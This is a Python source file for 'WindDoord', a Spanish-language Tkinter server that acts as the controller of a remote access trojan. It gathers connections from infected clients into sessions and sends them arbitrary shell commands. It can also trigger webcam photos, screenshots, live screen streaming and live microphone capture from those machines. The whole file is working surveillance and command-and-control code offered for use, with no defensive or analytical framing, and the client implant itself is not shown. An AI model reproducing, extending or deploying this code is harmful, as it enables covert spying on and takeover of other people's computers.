import socket
import cv2
import numpy as np
import pyaudio
import tkinter as tk
from tkinter import scrolledtext, messagebox
from threading import Thread

baner = """
 __    __ __ __  __ ____   ____     ___     ___   ____  ____  
 ||    || || ||\ || || \\  || \\   // \\   // \\  || \\ || \\ 
 \\ /\ // || ||\\|| ||  )) ||  )) ((   )) ((   )) ||_// ||  ))
  \V/\V/  || || \|| ||_//  ||_//   \\_//   \\_//  || \\ ||_// 
"""

IP = "0.0.0.0"
PORT = 8080
AUDIO_PORT = 4747

class ServerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("WindDoord - Servidor Multi-Sesión")
        self.root.geometry("600x700")

        # Lista de sesiones activas
        tk.Label(root, text="Sesiones Activas:").pack()
        self.session_listbox = tk.Listbox(root)
        self.session_listbox.pack(fill=tk.X, pady=5)

        self.btn_select_session = tk.Button(root, text="Seleccionar Sesión", command=self.select_session)
        self.btn_select_session.pack(fill=tk.X)

        # Área de texto para interacción
        self.text_area = scrolledtext.ScrolledText(root, width=70, height=15)
        self.text_area.pack(pady=10)

        # Entrada y botones de comandos
        self.command_entry = tk.Entry(root, width=50)
        self.command_entry.pack(pady=5)

        self.btn_command = tk.Button(root, text="Ejecutar Comando 🖥", command=self.send_command)
        self.btn_command.pack(fill=tk.X)

        self.btn_photo = tk.Button(root, text="Tomar Foto 📷", command=self.take_photo)
        self.btn_photo.pack(fill=tk.X)

        self.btn_screenshot = tk.Button(root, text="Capturar Pantalla 🖼", command=self.screenshot)
        self.btn_screenshot.pack(fill=tk.X)

        self.btn_live = tk.Button(root, text="Ver Escritorio en Tiempo Real 🖥", command=self.live_screen)
        self.btn_live.pack(fill=tk.X)

        self.btn_audio = tk.Button(root, text="Escuchar Audio 🎙️", command=self.start_audio_server)
        self.btn_audio.pack(fill=tk.X)

        self.btn_exit = tk.Button(root, text="Salir ❌", command=self.exit_server)
        self.btn_exit.pack(fill=tk.X)

        self.sessions = {}  # Diccionario de conexiones activas
        self.current_session = None

        # Iniciar servidor
        Thread(target=self.listen_for_connections, daemon=True).start()

    def log(self, message):
        """ Muestra mensajes en la interfaz """
        self.text_area.insert(tk.END, message + "\n")
        self.text_area.yview(tk.END)

    def listen_for_connections(self):
        """ Escucha conexiones y las agrega a la lista """
        self.s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.s.bind((IP, PORT))
        self.s.listen(5)
        self.log(f"{baner}")
        self.log(f"[*] Esperando conexiones en {IP}:{PORT}...")

        while True:
            conn, addr = self.s.accept()
            session_id = f"{addr[0]}:{addr[1]}"
            self.sessions[session_id] = conn
            self.session_listbox.insert(tk.END, session_id)
            self.log(f"[+] Nueva conexión: {session_id}")

    def select_session(self):
        """ Selecciona la sesión activa """
        selected_index = self.session_listbox.curselection()
        if not selected_index:
            messagebox.showwarning("Advertencia", "Selecciona una sesión")
            return
        
        session_id = self.session_listbox.get(selected_index)
        self.current_session = self.sessions[session_id]
        self.log(f"[*] Sesión activa: {session_id}")

    def send_command(self):
        """ Envía un comando a la sesión seleccionada """
        if not self.current_session:
            messagebox.showwarning("Advertencia", "No hay sesión activa")
            return

        command = self.command_entry.get()
        if not command:
            messagebox.showwarning("Advertencia", "El comando está vacío")
            return

        self.current_session.send(command.encode())
        response = self.current_session.recv(4096).decode("utf-8")
        self.log(f"Respuesta:\n{response}")

    def take_photo(self):
        """ Ordena al cliente tomar una foto con la cámara web """
        self.current_session.send(b"take_photo")
        self.receive_file("photo.jpg")
        self.log("[✔] Foto recibida: photo.jpg")

    def screenshot(self):
        """ Ordena al cliente capturar la pantalla """
        self.current_session.send(b"screenshot")
        self.receive_file("screenshot.jpg")
        self.log("[✔] Captura de pantalla recibida: screenshot.jpg")

    def receive_file(self, filename):
        """ Recibe un archivo desde el cliente """
        data = b""
        while True:
            packet = self.current_session.recv(4096)
            if b"<END>" in packet:
                data += packet.replace(b"<END>", b"")
                break
            data += packet
        with open(filename, "wb") as file:
            file.write(data)

    def live_screen(self):
        """ Ordena al cliente transmitir la pantalla en tiempo real """
        self.current_session.send(b"live_screen")
        self.receive_screenshot()

    def receive_screenshot(self):
        """ Recibe la pantalla en tiempo real """
        data = b""
        while True:
            packet = self.current_session.recv(4096)
            if not packet:
                break
            data += packet
            if b"<END>" in data:
                data = data.replace(b"<END>", b"")
                img_np = np.frombuffer(data, dtype=np.uint8)
                img = cv2.imdecode(img_np, cv2.IMREAD_COLOR)
                if img is not None:
                    cv2.imshow("Pantalla en tiempo real", img)
                    cv2.waitKey(1)
                data = b""

    def start_audio_server(self):
        """ Inicia la recepción de audio """
        if not self.current_session:
            self.log("[!] No hay sesión activa para recibir audio.")
            return

        Thread(target=self.receive_audio, daemon=True).start()

    def receive_audio(self):
        """ Recibe audio en tiempo real desde el cliente """
        CHUNK = 1024
        FORMAT = pyaudio.paInt16
        CHANNELS = 1
        RATE = 44100

        p = pyaudio.PyAudio()
        stream = p.open(format=FORMAT, channels=CHANNELS,
                        rate=RATE, output=True,
                        frames_per_buffer=CHUNK)

        try:
            self.current_session.send(b"start_audio")

            while True:
                data = self.current_session.recv(CHUNK)
                if not data:
                    break
                stream.write(data)

        except Exception as e:
            self.log(f"[!] Error en el servidor de audio: {e}")

        finally:
            stream.stop_stream()
            stream.close()
            p.terminate()

    def exit_server(self):
        """ Cierra el servidor y todas las conexiones """
        for session in self.sessions.values():
            session.send(b"exit")
            session.close()
        self.s.close()
        self.root.quit()

if __name__ == "__main__":
    root = tk.Tk()
    app = ServerApp(root)
    root.mainloop()
